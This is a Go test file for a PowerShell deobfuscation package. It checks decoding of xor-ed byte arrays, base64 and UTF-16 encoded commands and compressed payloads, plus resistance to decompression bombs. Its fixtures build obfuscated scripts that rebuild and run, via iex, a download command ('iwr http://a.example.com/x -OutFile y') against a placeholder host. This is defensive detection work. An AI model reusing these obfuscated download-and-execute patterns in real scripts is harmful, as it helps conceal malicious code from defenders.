package unmask

import (
	"bytes"
	"compress/flate"
	"compress/gzip"
	"encoding/base64"
	"runtime"
	"slices"
	"strconv"
	"strings"
	"testing"
	"time"
	"unicode/utf16"
)

func TestByteArrayDeclines(t *testing.T) {
	const list = "(107,117,109,110,111,112,113)"
	for _, src := range []string{
		`iex 'cls'; $k=gk; $b=` + list + `|%{[char]($_ -bxor $k)}`,
		`$b=` + list + `|%{[char]($_ -bxor $k)}`,
		`$b=` + list + `|%{[char]($k -bxor $_)}`,
		`$x = $y -bxor 3; $b=` + list + `|%{[char]($_ -bxor $k)}`,
		`$ports=(80,81,82,83,84)`,
		`$ports=(80,81,82,83,84); foo ($ports -join $sep)`,
		`try{$b=[char[]](80,0,0,0)}catch{}`,
		`iex 'cls'; $ports=(80,81,82,83,84); foo ($ports -join $sep)`,
	} {
		for _, l := range Run(src, Options{}).Layers {
			if strings.HasPrefix(l.Technique, "byte-array") {
				t.Errorf("Run(%q) made up %q", src, l.Output)
			}
		}
	}
	for src, want := range map[string]string{
		`$b=` + list + `|%{[char]($_ -bxor 3)}; foo $z`:                  "hvnmlsr",
		`$b=` + list + `|%{[char]$_}; foo $z`:                            "kumnopq",
		`$b=` + list + `; foo ($b|%{$_ -as 'char'}) $z`:                  "kumnopq",
		`$b=` + list + `; foo ($b|%{[Convert]::ToChar([int]$_)}) $z`:     "kumnopq",
		`$b=` + list + `; foo ([Text.Encoding]::ASCII.GetString($b)) $z`: "kumnopq",
	} {
		if out, _, _ := byteArray(src); out != want {
			t.Errorf("byteArray(%q) = %q, want %q", src, out, want)
		}
	}
}

// TestPayloadBehindBlob: what decodes to no text does not hide what follows.
func TestPayloadBehindBlob(t *testing.T) {
	lit := func(b []byte) string {
		return "[Convert]::FromBase64String('" + base64.StdEncoding.EncodeToString(b) + "')"
	}
	binary := []byte("\x00\x01\xfe\xff\x90\x91\x92\x93\x00\x01\xfe\xff")
	const text = "iwr http://a.example.com/x"
	enc := encodedCommandScript(text)
	enc = enc[strings.LastIndexByte(enc, ' ')+1:]
	for _, src := range []string{
		"$k=" + lit(binary) + "; $z=" + lit([]byte(text)),
		"$k=" + lit([]byte("\x01\x00\x02\x00\x03\x00\x00\x00\x04\x00")) + "; $z=" + lit([]byte(text)), // no UTF-16 either
		"$j='FromBase64String(''=AAA'')'; $z=" + lit([]byte(text)),
		"$k=" + lit(binary) + "; $z=" + lit(deflated(t, []byte(text))) + " # IO.Compression.DeflateStream",
		"foo -e " + base64.StdEncoding.EncodeToString(binary) + "; bar -enc " + enc,
		"foo -e Something -enc " + enc,
	} {
		if r := Run(src, Options{}); last(r) != text {
			t.Errorf("Run(%q)\n%s", src, layersOf(r))
		}
	}
}

// TestManyBlobs: many payloads that fail, or what they inflate to, are not
// much work, which what is allocated for them tells.
func TestManyBlobs(t *testing.T) {
	bomb := base64.StdEncoding.EncodeToString(deflated(t, make([]byte, inflateLimit)))
	var zipped bytes.Buffer
	zw := gzip.NewWriter(&zipped)
	if _, err := zw.Write(make([]byte, inflateLimit)); err != nil {
		t.Fatal(err)
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	gzipBomb := base64.StdEncoding.EncodeToString(zipped.Bytes())
	for _, unit := range []string{
		"FromBase64String('" + gzipBomb + "');Compression;",
		"FromBase64String('" + bomb + "');Compression;", "FromBase64String('AAEC');Compression;", "FromBase64String('AAEC');",
		"FromBase64String('=AAA');", " -e AAECAwQF", " -e =AAAAAAA",
	} {
		src := strings.Repeat(unit, 1<<20/len(unit))
		var before, after runtime.MemStats
		runtime.ReadMemStats(&before)
		base64Literal(src)
		encodedCommand(src)
		runtime.ReadMemStats(&after)
		if n := (after.TotalAlloc - before.TotalAlloc) >> 20; n > 256 {
			t.Errorf("%.40q: %d MB", unit, n)
		}
	}
}

func deflated(t *testing.T, b []byte) []byte {
	t.Helper()
	var out bytes.Buffer
	w, err := flate.NewWriter(&out, flate.BestCompression)
	if err != nil {
		t.Fatal(err)
	}
	if _, err = w.Write(b); err != nil {
		t.Fatal(err)
	}
	if err = w.Close(); err != nil {
		t.Fatal(err)
	}
	return out.Bytes()
}

// numbers writes s as a list of numbers, each xored with key.
func numbers(s string, key byte) string {
	out := make([]string, len(s))
	for i := range len(s) {
		out[i] = strconv.Itoa(int(s[i] ^ key))
	}
	return strings.Join(out, ",")
}

func utf16Base64(s string) string {
	var b []byte
	for _, u := range utf16.Encode([]rune(s)) {
		b = append(b, byte(u), byte(u>>8))
	}
	return base64.StdEncoding.EncodeToString(b)
}

func TestTextWithMarks(t *testing.T) {
	lit := func(b64 string) string {
		return "[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('" + b64 + "'))"
	}
	plain := func(s string) string { return base64.StdEncoding.EncodeToString([]byte(s)) }
	for src, want := range map[string]string{
		"foo $q " + lit(utf16Base64("\ufeffcls")):                          "cls",
		"foo $q " + lit(utf16Base64("dir\x00")):                            "dir",
		"foo $q " + lit(utf16Base64("cmd.exe\x00")):                        "cmd.exe",
		"foo $q " + lit(utf16Base64("a.example.com\x00\x00")):              "a.example.com",
		"foo $q " + lit(plain("\ufeffcls")):                                "cls",
		"foo $q " + lit(plain("dir\x00\x00")):                              "dir",
		"foo $q " + lit(plain("http://a.example.com/x\x00")):               "http://a.example.com/x",
		"foo -enc " + utf16Base64("\ufeffcls;dir"):                         "cls;dir",
		"foo -enc " + utf16Base64("cmd.exe\x00"):                           "cmd.exe",
		"try{foo ((" + numbers("dir c:\x00", 0) + ")|%{[char]$_})}catch{}": "dir c:",
	} {
		r := Run(src, Options{})
		if last(r) != want {
			t.Errorf("Run(%q)\n%s\nwant %q", src, layersOf(r), want)
		}
		for _, i := range r.IOCs {
			if strings.ContainsAny(i.Value, "\x00\ufeff") {
				t.Errorf("Run(%q): indicator %q", src, i.Value)
			}
		}
	}
	for _, src := range []string{"foo $q " + lit(utf16Base64("\x00\x00\x00")), "foo -enc " + utf16Base64("\ufeff\x00\x00\x00")} {
		if r := Run(src, Options{}); len(r.Layers) != 0 {
			t.Errorf("Run(%q): %s", src, layersOf(r))
		}
	}
}

func TestEncodedCommandInAnyScript(t *testing.T) {
	for _, text := range []string{
		"Write-Host 'Привет, это довольно длинное сообщение для вас'", "echo 你好世界这是一条相当长的消息用于测试", "# Çalıştır\ndir",
	} {
		if r := Run("foo -enc "+utf16Base64(text), Options{}); last(r) != text {
			t.Errorf("%q\n%s", text, layersOf(r))
		}
	}
	// Any six bytes make three characters, often Chinese ones.
	for _, src := range []string{"grep -e password file", "foo -enc deadbeefcafe", "foo -e abcdefghijklmnop"} {
		if r := Run(src, Options{}); len(r.Layers) != 0 {
			t.Errorf("Run(%q): %s", src, layersOf(r))
		}
	}
}

const listed = "iwr http://a.example.com/x -OutFile y"

// all is every layer of a Run of src, a line each.
func all(src string) string {
	var out []string
	for _, l := range Run(src, Options{}).Layers {
		out = append(out, l.Output)
	}
	return strings.Join(out, "\n")
}

func TestByteArrayConversions(t *testing.T) {
	list := numbers(listed, 0)
	for _, src := range []string{
		`try{iex (-join((` + list + `)|%{[System.Char]$_}))}catch{}`,
		`function d([int[]]$a){return -join [System.Char[]]$a}; iex (d @(` + list + `))`,
		`$s=@(); foreach($c in @(` + list + `)){$s+=[System.Char]$c}; iex ($s -join '')`,
		`try{iex (-join [Text.Encoding]::ASCII.GetChars((` + list + `)))}catch{}`,
		`try{iex (-join((` + list + `)|%{[Microsoft.VisualBasic.Strings]::ChrW($_)}))}catch{}`,
		`try{iex (-join((` + list + `)|%{[Microsoft.VisualBasic.Strings]::Chr($_)}))}catch{}`,
		`try{iex (-join((` + list + `)|%{$_ -as [System.Char]}))}catch{}`,
		`try{iex (-join((` + list + `)|%{[ char ]$_}))}catch{}`,
		`try{iex (-join((` + list + `)|%{[char]([int]$_)}))}catch{}`,
		`try{iex (-join((` + list + `)|%{[Convert]::ToChar($_)}))}catch{}`,
		`try{iex ([string]::Join('',[char[]](` + list + `)))}catch{}`,
	} {
		if got := all(src); !strings.Contains(got, listed) {
			t.Errorf("Run(%q)\n%s", src, got)
		}
	}
}

func TestByteArrayKeys(t *testing.T) {
	a, b := listed, "Get-Date | Out-Null"
	for src, want := range map[string]string{
		`function g($b,$k){$b|%{$_ -bxor $k}}; try{iex (-join((` + numbers(a, 53) + `)|%{[char]($_ -bxor 53)}))}catch{}`:                               a,
		`function g($b,$k){$b|%{$_ -bxor $k}}; try{iex (-join((` + numbers(a, 0) + `)|%{[char]$_}))}catch{}`:                                           a,
		`try{iex (-join((` + numbers(a, 53) + `)|%{[char]($_ -bxor 53)})); iex (-join((` + numbers(b, 7) + `)|%{[char]($_ -bxor 7)}))}catch{}`:         a,
		`try{iex (-join((` + numbers(b, 7) + `)|%{[char]($_ -bxor 7)})); iex (-join((` + numbers(a, 53) + `)|%{[char]($_ -bxor 53)}))}catch{}`:         a,
		`try{iex (-join((` + numbers(a, 53) + `)|%{[char]($_ -bxor $k)})); iex (-join((` + numbers(b, 7) + `)|%{[char]($_ -bxor 7)}))}catch{}`:         b,
		`try{iex (-join((` + numbers(a, 53) + `) | foreach { $x = $_; [char]($x -bxor '0x35') }))}catch{}; $y = $z -bxor 3`:                            a,
		`$b=(` + numbers(a, 53) + "); foo $q\n$b|%{[char]($_ -bxor 53)}":                                                                               a,
		`function d($a){-join($a|%{[char]($_ -bxor 53)})}; try{iex (d @(` + numbers(a, 53) + `))}catch{}`:                                              a,
		`$a=(` + numbers(a, 53) + `); $b=(` + numbers(b, 7) + `); foo $q ($a|%{[char]($_ -bxor 53)}) ($b|%{[char]($_ -bxor 7)})`:                       "",
		`$k=gk; $ports=(80,81,82,83,84); try{iex (-join((` + numbers(a, 53) + `)|%{[char]($_ -bxor $k)}))}catch{}`:                                     "",
		`$ports=(80,81,82,83,84,80,81,82,83,84,80,81,82,83,84,80,81,82,83,84); try{iex (-join((` + numbers(b, 7) + `)|%{[char]($_ -bxor 7)}))}catch{}`: b,
		`function d($s){$s|%{$_ -bxor 53}}; $s=(` + numbers(a, 0) + `)|%{[char]$_}; iex (-join $s)`:                                                    a, // another $s
		`$ports=(80,81,82,83,84); $q = $x + [char]39`:                                                                                                  "",
	} {
		if out, _, _ := byteArray(src); out != want {
			t.Errorf("byteArray(%q)\n got %q\nwant %q", src, out, want)
		}
	}
}

func TestManyLists(t *testing.T) {
	size := 1 << 20
	if underRace() {
		size /= 16
	}
	for _, unit := range []string{"1,2,3,4 ", "(80,81,82,83)|%{", "[char[]](80,81,82,83)-bxor $x ", "-bxor 3;(80,81,82,83);", "(80,81,82,83", "[char]$x",
		"[char]", "[char] ", "[char](", "-bxor 3;", "$b=(80,81,82,83)\n", "$b ", "(80,81,82,83\n",
	} {
		src := "1,2,3,4 " + strings.Repeat(unit, size/len(unit))
		took := time.Hour
		for range 3 { // the machine may be busy
			start := time.Now()
			byteArray(src)
			took = min(took, time.Since(start))
		}
		if took > 3*time.Second {
			t.Errorf("%q took %v", unit, took)
		}
	}
}

// TestByteArrayCutOff: a list cut off before what is done with it is taken for
// text only if it reads like some.
func TestByteArrayCutOff(t *testing.T) {
	list := numbers(listed, 0)
	for _, src := range []string{
		`iex(-JOIN ((` + list, `try{iex(-JOIN ((` + list + `,`, `iex([string]::Join('',((` + list + `)|%{ [char]( $_`, `iex(-join[char[]]( ` + list,
	} {
		if got, _, _ := byteArray(src); got != listed {
			t.Errorf("byteArray(%q) = %q", src, got)
		}
	}
	for _, key := range []byte{3, 0x1b, 0x2a, 0x43, 0x5a} {
		list := numbers(listed, key)
		for _, src := range []string{
			`iex(-JOIN ((` + list, `iex(-JOIN ((` + list + `)|%{[char]($_`, `iex(-JOIN ((` + list + `)|%{[char]($_ -bxor `,
			`iex(-JOIN ((` + list + `)|%{[char]($_ -bxor 0`, `iex(-JOIN ([char[]](` + list + `)|%{`,
		} {
			if _, detail, ok := byteArray(src); ok {
				t.Errorf("key %#x: %q made up (%s)", key, src, detail)
			}
		}
	}
	if out, _, _ := byteArray(`foo $q (-join ((` + numbers("Write-Host Hello", 0) + `,11`); out != "Write-Host Hello" {
		t.Errorf("half a number at the end: %q", out)
	}
	src := `function d($a){-join($a|%{[char]($_ -bxor 3)})}; iex (d (` + numbers("Write-Host Hello", 3) + `,10` // of 106
	if out, _, _ := byteArray(src); out != "Write-Host Hello" {
		t.Errorf("half a number at the end, xored: %q", out)
	}
}

// TestByteArrayLaterKey: characters made of a list may be xored later on.
func TestByteArrayLaterKey(t *testing.T) {
	for _, src := range []string{
		`try{$b=[char[]](LIST); for($i=0;$i -lt $b.Length;$i++){$b[$i]=[char]([int]$b[$i] -bxor KEY)}; iex (-join $b)}catch{}`,
		`function dec($s){-join($s.ToCharArray()|%{[char]([int]$_ -bxor KEY)})}; iex (dec ([Text.Encoding]::ASCII.GetString([byte[]](LIST))))`,
	} {
		src = strings.Replace(src, "LIST", numbers(listed, 3), 1)
		if out, _, _ := byteArray(strings.Replace(src, "KEY", "3", 1)); out != listed {
			t.Errorf("byteArray(%q) = %q", src, out)
		}
		if out, _, ok := byteArray(strings.Replace(src, "KEY", "$k", 1)); ok {
			t.Errorf("byteArray(%q) with an unknown key made up %q", src, out)
		}
	}
}

// TestByteArrayArithmetic: what is worked out in another way than with one
// -bxor and a number is not shown as it stands in the list.
func TestByteArrayArithmetic(t *testing.T) {
	keys := []int{3, 4, 5, 6}
	for by, encode := range map[string]func(i, c int) int{
		"$_ - 1":                     func(_, c int) int { return c + 1 },
		"$_-1":                       func(_, c int) int { return c + 1 },
		"$_ + $n":                    func(_, c int) int { return c - 2 },
		"255 - $_":                   func(_, c int) int { return 255 - c },
		"$_ -shr 1":                  func(_, c int) int { return c << 1 },
		"$_ / 2":                     func(_, c int) int { return c << 1 },
		"-bnot $_ -band 255":         func(_, c int) int { return ^c & 255 },
		"$_ -bxor (3,4,5,6)[$i++%4]": func(i, c int) int { return c ^ keys[i%4] },
		"$_ -bxor $k[$i++%4]":        func(i, c int) int { return c ^ keys[i%4] },
		"$_ -bxor (3+$i++)":          func(i, c int) int { return c ^ (3 + i) },
		"$_ -bxor 3+$n":              func(_, c int) int { return c ^ 5 },
		"$_ -bxor 3 -bxor $n":        func(_, c int) int { return c ^ 1 },
		"($_ -bxor 3) - 1":           func(_, c int) int { return (c + 1) ^ 3 },
	} {
		codes := make([]string, len(listed))
		for i := range len(listed) {
			codes[i] = strconv.Itoa(encode(i, int(listed[i])))
		}
		list := "(" + strings.Join(codes, ",") + ")"
		for _, src := range []string{
			"try{iex (-join(" + list + "|%{[char](" + by + ")}))}catch{}",
			"try{$b=" + list + "; iex (-join($b|%{[char](" + by + ")}))}catch{}",
			"function d($a){-join($a|%{[char](" + by + ")})}; try{iex (d " + list + ")}catch{}",
			"function d($a){-join($a|%{[char](" + by + ")})}; try{iex (d ([char[]]" + list + "))}catch{}",
		} {
			if out, detail, ok := byteArray(src); ok {
				t.Errorf("%q made up %q (%s)", src, out, detail)
			}
		}
	}
}

func TestByteArrayLines(t *testing.T) {
	for _, src := range []string{
		"try{iex (-join(@(\n" + numbers(listed, 9) + "\n)|%{[char]($_ -bxor 9)}))}catch{}; $y = $z -bxor 3",
		"try{iex (-join(@(\r\n" + numbers(listed, 9) + "\r\n) |\r\n %{[char]($_ -bxor 9)}))}catch{}; $y = $z -bxor 3",
	} {
		if out, _, _ := byteArray(src); out != listed {
			t.Errorf("byteArray(%q) = %q", src, out)
		}
	}
}

// TestByteArrayUnrelated: a conversion or a key that nothing ties to the list
// does not make text of any numbers.
func TestByteArrayUnrelated(t *testing.T) {
	for _, src := range []string{
		`$ports=(80,81,82,83,84); foo ([char]$x)`,
		`$ports=(80,81,82,83,84); $y=$z -bxor 3`,
		`$ports=(80,81,82,83,84); foreach($p in $ports){foo $p}; $b=gc x; $b|%{[char]($_ -bxor 3)}`,
		`$b=[char[]](` + numbers(listed, 3) + `); for($i=0;$i -lt $b.Le`,
		// 0x20 swaps upper and lower case, and makes a NUL of a blank.
		`function d($a){-join($a|%{[char]($_ -bxor $k)})}; iex (d ([char[]](` + numbers("function f{return(New-Object Net.WebClient)}", 0x20) + `)))`,
	} {
		if out, detail, ok := byteArray(src); ok {
			t.Errorf("%q made up %q (%s)", src, out, detail)
		}
	}
}

// inTry is a script in which the evaluator knows no variable. LIT is listed in
// base64, in quotes.
const inTry = `try{$b=LIT; MORE; iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($b)))}catch{}`

func withLiteral(src string) string {
	return strings.ReplaceAll(src, "LIT", "'"+base64.StdEncoding.EncodeToString([]byte(listed))+"'")
}

func TestBase64Variable(t *testing.T) {
	b64 := base64.StdEncoding.EncodeToString
	for src, technique := range map[string]string{
		strings.Replace(inTry, "MORE", `if($b.Length){foo "it is $b"}; if($b){foo -x $b -y; foo $b | bar}; foreach($c in $b){}; $c = $b; return $b`, 1): "base64 (utf-8)",
		strings.Replace(inTry, "MORE", "foo -b $x.b; $bb = 'x'; $env:b = 'x' <# $b = 1 #>", 1):                                                          "base64 (utf-8)",
		`$B = LIT; if($x){foo ([Convert]::FromBase64String( "${b}" ))}`:                                                                                 "base64 (utf-8)",
		"if($x){\n [string]$script:b = LIT # comment\n foo ([Convert]::FromBase64String($b))\n}":                                                        "base64 (utf-8)",
		"if($x){foo ([Convert]::FromBase64String(\"$global:b\"))}\n$b = @'\n" + b64([]byte(listed)) + "\n'@":                                            "base64 (utf-8)",
		`$k="AAEC"; $b=LIT; try{foo ([Convert]::FromBase64String($k)) ([Convert]::FromBase64String($b))}catch{}`:                                        "base64 (utf-8)",
		`iex 'cls'; $b=LIT; try{foo ([Convert]::FromBase64String($b))}catch{}`:                                                                          "base64 (utf-8)",
		`try{$b="` + utf16Base64(listed) + `"; foo ([Convert]::FromBase64String($b))}catch{}`:                                                           "base64 (utf-16le)",
		`try{$b='` + b64(deflated(t, []byte(listed))) + `'; foo ([Convert]::FromBase64String($b)) Compression}catch{}`:                                  "base64 (deflate)",
		`function d([string]$s){[Convert]::FromBase64String($s)}; foo (d LIT)`:                                                                          "base64 (utf-8)",
		"function Get-It\n{\n param([string] $s)\n [Convert]::FromBase64String($s)\n}\nGet-It(LIT)":                                                     "base64 (utf-8)",
	} {
		src = withLiteral(src)
		if !slices.Contains(Run(src, Options{}).Layers, Layer{Technique: technique, Output: listed}) {
			t.Errorf("Run(%q)\n%s\nwant %s", src, layersOf(Run(src, Options{})), technique)
		}
	}
}

// TestBase64VariableDeclines: what may give the variable another value.
func TestBase64VariableDeclines(t *testing.T) {
	const function = `function d($s){[Convert]::FromBase64String($s)}; `
	scripts := []string{
		`try{$b=LIT.Replace('a','b'); foo ([Convert]::FromBase64String($b))}catch{}`,
		`try{$b=LIT -replace 'a','b'; foo ([Convert]::FromBase64String($b))}catch{}`,
		`try{$b=LIT,'x'; foo ([Convert]::FromBase64String($b))}catch{}`,
		`try{$b=foo LIT; foo ([Convert]::FromBase64String($b))}catch{}`,
		`try{[char[]]$b=LIT; foo ([Convert]::FromBase64String($b))}catch{}`,
		`try{$b="$x` + strings.Trim(withLiteral("LIT"), "'") + `"; foo ([Convert]::FromBase64String($b))}catch{}`,
		`try{$_=LIT; foo ([Convert]::FromBase64String($_))}catch{}`,
		`try{@{$b=LIT}; foo ([Convert]::FromBase64String($b))}catch{}`,
		`try{$x.$b=LIT; foo ([Convert]::FromBase64String($b))}catch{}`,
		`try{$b=LIT; foo ([Convert]::FromBase64String($b+$c)) ([Convert]::FromBase64String($b.Trim('='))) ([Convert]::FromBase64String($c))}catch{}`,
		`try{$b=LIT; foo '[Convert]::FromBase64String($c)' # FromBase64String($b)` + "\n}catch{}",
		`param($b=LIT); foo ([Convert]::FromBase64String($b))`,
		`&{param($b) foo ([Convert]::FromBase64String($b))} LIT`,
		`iex 'cls'; $b='AAEC'; try{$b=LIT; foo ([Convert]::FromBase64String($b))}catch{}`,
		function + `foo (d LIT); foo (d 'AAEC')`,
		function + `foo (d LIT 'x')`,
		function + `foo (d $x); foo LIT`,
		function + `foo (d (LIT+$x))`,
		function + `foo (d LIT); $s = 'AAEC'`,
		function + `foo (d LIT); sal e d; foo (e 'AAEC')`,
		function + `foo (d LIT); function d($t){}`,
		function + `foo (d LIT); function e($s){}`,
		function + `foo (d LIT); . d 'AAEC'`,
		function + `foo (d LIT); $function:d = {}`,
		function + `foo d LIT`,
		`function d {{param($s) [Convert]::FromBase64String($s)}}; foo (d LIT)`,
		`try{foo $b=LIT; foo ([Convert]::FromBase64String($b))}catch{}`,
		"&{param(\n$b=LIT\n) foo ([Convert]::FromBase64String($b))} $x",
		function + `foo (d $x); &{param($s) foo}`,
		`function d($s){foo {param($t) [Convert]::FromBase64String($t)}}; foo (d LIT)`,
		`function d($a,$s){[Convert]::FromBase64String($s)}; foo (d LIT)`,
		`function d($s='AAEC'){[Convert]::FromBase64String($s)}; foo (d LIT)`,
		`function d([byte[]]$s){[Convert]::FromBase64String($s)}; foo (d LIT)`,
		`function d($s){[Convert]::FromBase64String($s)}; &{param($t) foo} (d $x) LIT`,
	}
	for _, more := range []string{
		"$b = LIT", "$B = 'x'", "$script:b = 'x'", "${b} = 'x'", "$b = $c", "$b += 'x'", "$b ??= 'x'", "$b++", "--$b", "return $b++", "return ++$b", "$c = $b = 'x'", "$c = $b++", "$b = $b -replace 'a','b'",
		"$a, $b = 'x', 'y'", "$b, $a = 'x', 'y'", "($b) = 'x'", "Set-Variable b x", "sv ('b') x", "nv -Name $n -Value x", "'x' | Set-Variable $n",
		"& 'Set-Variable' b x", "Utility\\Set-Variable $n x", "Clear-Variable *", "rv $n", "si variable:$n x", "$variable:b = 'x'",
		"$ExecutionContext.SessionState.PSVariable.Set($n, 'x')", "foo ([ref]$b)", "foo ([ref] ($b))", "foreach($b in $c){}", "foreach ($b\nin $c){}",
		"function e($b){}", "filter e($b){}", "[Convert]::FromBase64String($b){}; $b += 'x'", "function e{param([int]$b) 1}", "foo {param($a, $b)}", "foo -OutVariable b", "foo -ov:b", "foo -ov +b", "tee -Variable 'b'",
		"(gv b).Value = 'x'", `foo '$b = "x"; bar $q'`, "foo \"`$b = 1\"", `foo "$($b = 'x')"`, "foo 'sv q 1'", "class a { $b }", "data b { 'x' }",
	} {
		scripts = append(scripts, strings.Replace(inTry, "MORE", more, 1))
	}
	for _, src := range scripts {
		src = withLiteral(src)
		if got := all(src); strings.Contains("\n"+got+"\n", "\n"+listed+"\n") {
			t.Errorf("Run(%q)\n%s", src, got)
		}
	}
}

// TestBase64VariableMixed: what is worked out from the bytes first is shown
// only if they are a script already.
func TestBase64VariableMixed(t *testing.T) {
	mix := func(f func(i int) byte) string {
		b := make([]byte, len(listed))
		for i := range b {
			b[i] = f(i)
		}
		return base64.StdEncoding.EncodeToString(b)
	}
	for by, lit := range map[string]string{
		"$c=$c|%{$_ -bxor 3}":                                 mix(func(i int) byte { return listed[i] ^ 3 }),
		"$c=$c|%{$_ -bxor $k}":                                mix(func(i int) byte { return listed[i] ^ 1 }),
		"$c=$c|%{$_ - 1}":                                     mix(func(i int) byte { return listed[i] + 1 }),
		"[array]::Reverse($c)":                                mix(func(i int) byte { return listed[len(listed)-1-i] }),
		"$c=$c[-1..-($c.Length)]":                             mix(func(i int) byte { return listed[len(listed)-1-i] }),
		"$c=$a.CreateDecryptor().TransformFinalBlock($c,0,9)": mix(func(i int) byte { return listed[i] ^ byte(i%8) }),
	} {
		src := "try{$b='" + lit + "'; $c=[Convert]::FromBase64String($b); " + by + "; iex ([Text.Encoding]::UTF8.GetString($c))}catch{}"
		if out, detail, ok := base64Variable(src); ok {
			t.Errorf("%q made up %q (%s)", src, out, detail)
		}
		src = strings.Replace(src, lit, base64.StdEncoding.EncodeToString([]byte(listed)), 1)
		if out, _, _ := base64Variable(src); out != listed {
			t.Errorf("base64Variable(%q) = %q", src, out)
		}
	}
}

func TestManyVariables(t *testing.T) {
	size := 1 << 20
	if underRace() {
		size /= 16
	}
	ref := "[Convert]::FromBase64String($b);"
	number := func(unit string) string {
		var b strings.Builder
		for i := 0; b.Len() < size; i++ {
			b.WriteString(strings.ReplaceAll(unit, "N", strconv.Itoa(i)))
		}
		return b.String()
	}
	for _, src := range []string{
		number("$bN='AAEC';[Convert]::FromBase64String($bN);"), number("$bN='AAEC';") + strings.Repeat(ref, size/len(ref)),
		"$b='AAEC';" + strings.Repeat(ref, size/len(ref)), number("function dN($sN){[Convert]::FromBase64String($sN)};dN 'AAEC';"),
		number("$aN,") + ref, ref + strings.Repeat("(", size), ref + strings.Repeat("$b=", size/3), ref + strings.Repeat("function d(", size/11),
		ref + strings.Repeat("[ref](", size/6) + "$b", ref + strings.Repeat("\"$b\" ", size/5), ref + strings.Repeat("\n$b", size/3),
		"$b='" + strings.Repeat("AAEC", size/4) + "';" + strings.Repeat(ref, size/len(ref)),
	} {
		took := time.Hour
		for range 3 { // the machine may be busy
			start := time.Now()
			base64Variable(src)
			took = min(took, time.Since(start))
		}
		if took > 3*time.Second {
			t.Errorf("%.60q took %v", src, took)
		}
	}
}
